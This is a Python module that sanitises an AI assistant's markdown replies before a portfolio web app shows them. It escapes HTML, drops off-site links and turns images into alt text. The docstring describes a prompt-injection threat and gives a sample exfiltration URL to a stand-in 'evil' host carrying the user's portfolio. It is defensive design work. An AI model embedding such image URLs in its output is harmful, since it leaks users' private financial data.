"""Pedro's text to HTML (chat-ui.md, "Rendering Pedro's text"; PD-25).

Model output is untrusted input (agent's contract and its `prompt-injection` rule): a reply can
carry whatever a prompt injection put in it. So `web`, the one renderer, decides every byte:

- Markdown with raw HTML off: any HTML in the text is escaped text.
- A link keeps its `href` only for a path on this site, through `theme.safe_next`, the same
  check every redirect target passes. Any other link (off-site, protocol-relative, `javascript:`,
  `data:`, a relative path) renders as its text. Every link is let through the parser first,
  so a refused one shows as its text rather than as raw `[text](url)` source.
- No images: an image is its alt text. An image URL is an exfiltration channel (a reply that
  loads `https://evil/?q=<portfolio>`); the CSP's `img-src 'self'` is the backstop, not the plan.
- Headings become bold paragraphs, so a reply adds nothing to the page's outline.
- Tables are allowed (agreed in PD-24's review) and styled like the holdings table.
- Figures and known tickers go in mono (the brand's rule for every number). Text gets no gain
  or loss colour: a colour needs a sign the renderer can trust, and a pattern over prose can't
  supply one.

markdown-it-py's `commonmark` preset with `html: False` escapes raw HTML; tables are its GFM
extension, enabled by name.
"""

import re
from collections.abc import Sequence

from markdown_it import MarkdownIt
from markdown_it.common.utils import escapeHtml
from markdown_it.rules_core import StateCore
from markdown_it.token import Token
from markupsafe import Markup
from web.api.theme import safe_next

# A figure: an ISO date, or a number with something that makes it a figure rather than a count
# (a sign, a currency, a decimal point, a thousands separator or a percent sign). "3 years" and
# "10 positions" stay text. The minus may be U+2212, as web's own formatting writes it.
_FIGURE = re.compile(
    r"(?<![\w.,])"
    r"(?:(?P<date>\d{4}-\d{2}-\d{2})"
    r"|(?P<sign>[+\-−])?(?P<cur>[€$£])?"
    r"(?P<num>\d{1,3}(?:,\d{3})+(?:\.\d+)?|\d+(?:\.\d+)?)(?P<pct>%)?)"
    r"(?![\w])"
)
# Something shaped like a ticker (agent's own pattern for one, PageContext.mix); only one in
# the caller's set of the user's tickers is wrapped, so "ETF" or "USD" never is.
_TICKER = re.compile(r"(?<![\w.\-])[A-Z0-9][A-Z0-9.\-]{0,14}")


def _is_figure(match: re.Match) -> bool:
    if match.group("date"):
        return True
    number = match.group("num")
    return bool(
        match.group("sign")
        or match.group("cur")
        or match.group("pct")
        or "." in number
        or "," in number
    )


def _mono_spans(text: str, tickers: frozenset[str]) -> list[tuple[int, int]]:
    spans: list[tuple[int, int]] = []
    if tickers:
        for match in _TICKER.finditer(text):
            # A sentence's full stop isn't part of the ticker: "is VWCE.DE." wraps "VWCE.DE".
            word = match.group(0).rstrip(".-")
            end = match.start() + len(word)
            followed_by_word = end < len(text) and (text[end].isalnum() or text[end] == "_")
            if word in tickers and not followed_by_word:
                spans.append((match.start(), end))
    for match in _FIGURE.finditer(text):
        start, end = match.span()
        if _is_figure(match) and not any(s < end and start < e for s, e in spans):
            spans.append((start, end))
    return sorted(spans)


def _decorate(text: str, tickers: frozenset[str]) -> str:
    """`text` escaped, with each figure and known ticker in a mono span."""
    out, cursor = [], 0
    for start, end in _mono_spans(text, tickers):
        out.append(escapeHtml(text[cursor:start]))
        out.append(f'<span class="mono">{escapeHtml(text[start:end])}</span>')
        cursor = end
    out.append(escapeHtml(text[cursor:]))
    return "".join(out)


def _same_origin(href: str) -> bool:
    return href.startswith("/") and safe_next(href) == href


def _alt_text(image: Token) -> str:
    return "".join(child.content for child in image.children or ())


def _sanitize_inline(state: StateCore) -> None:
    """Drop every link that leaves the site (keeping its text) and turn every image into its alt
    text. A core rule, so it sees the parsed tokens before any renderer does."""
    for block in state.tokens:
        if block.type != "inline" or not block.children:
            continue
        children: list[Token] = []
        kept_links: list[bool] = []
        for token in block.children:
            if token.type == "link_open":
                keep = _same_origin(str(token.attrGet("href") or ""))
                kept_links.append(keep)
                if keep:
                    children.append(token)
            elif token.type == "link_close":
                if kept_links.pop():
                    children.append(token)
            elif token.type == "image":
                text = Token("text", "", 0)
                text.content = _alt_text(token)
                children.append(text)
            else:
                children.append(token)
        block.children = children


def _text(self, tokens: Sequence[Token], idx: int, options, env) -> str:
    return _decorate(tokens[idx].content, env.get("known_tickers", frozenset()))


def _heading_open(self, tokens, idx, options, env) -> str:
    return "<p><strong>"


def _heading_close(self, tokens, idx, options, env) -> str:
    return "</strong></p>\n"


def _table_open(self, tokens, idx, options, env) -> str:
    return '<table class="positions-table">\n'


def _build() -> MarkdownIt:
    md = MarkdownIt("commonmark", {"html": False}).enable("table")
    # Parse every link, whatever its scheme, so _sanitize_inline can render a refused one as its
    # text. Safe because that rule drops the href of anything not on this site.
    md.validateLink = lambda url: True
    md.core.ruler.push("pedro_sanitize_inline", _sanitize_inline)
    md.add_render_rule("text", _text)
    md.add_render_rule("heading_open", _heading_open)
    md.add_render_rule("heading_close", _heading_close)
    md.add_render_rule("table_open", _table_open)
    return md


_MD = _build()


def render_markdown(text: str, *, known_tickers: frozenset[str] = frozenset()) -> Markup:
    """Pedro's text as safe HTML. `known_tickers` are the user's tickers, which go in mono."""
    return Markup(_MD.render(text, {"known_tickers": known_tickers}))
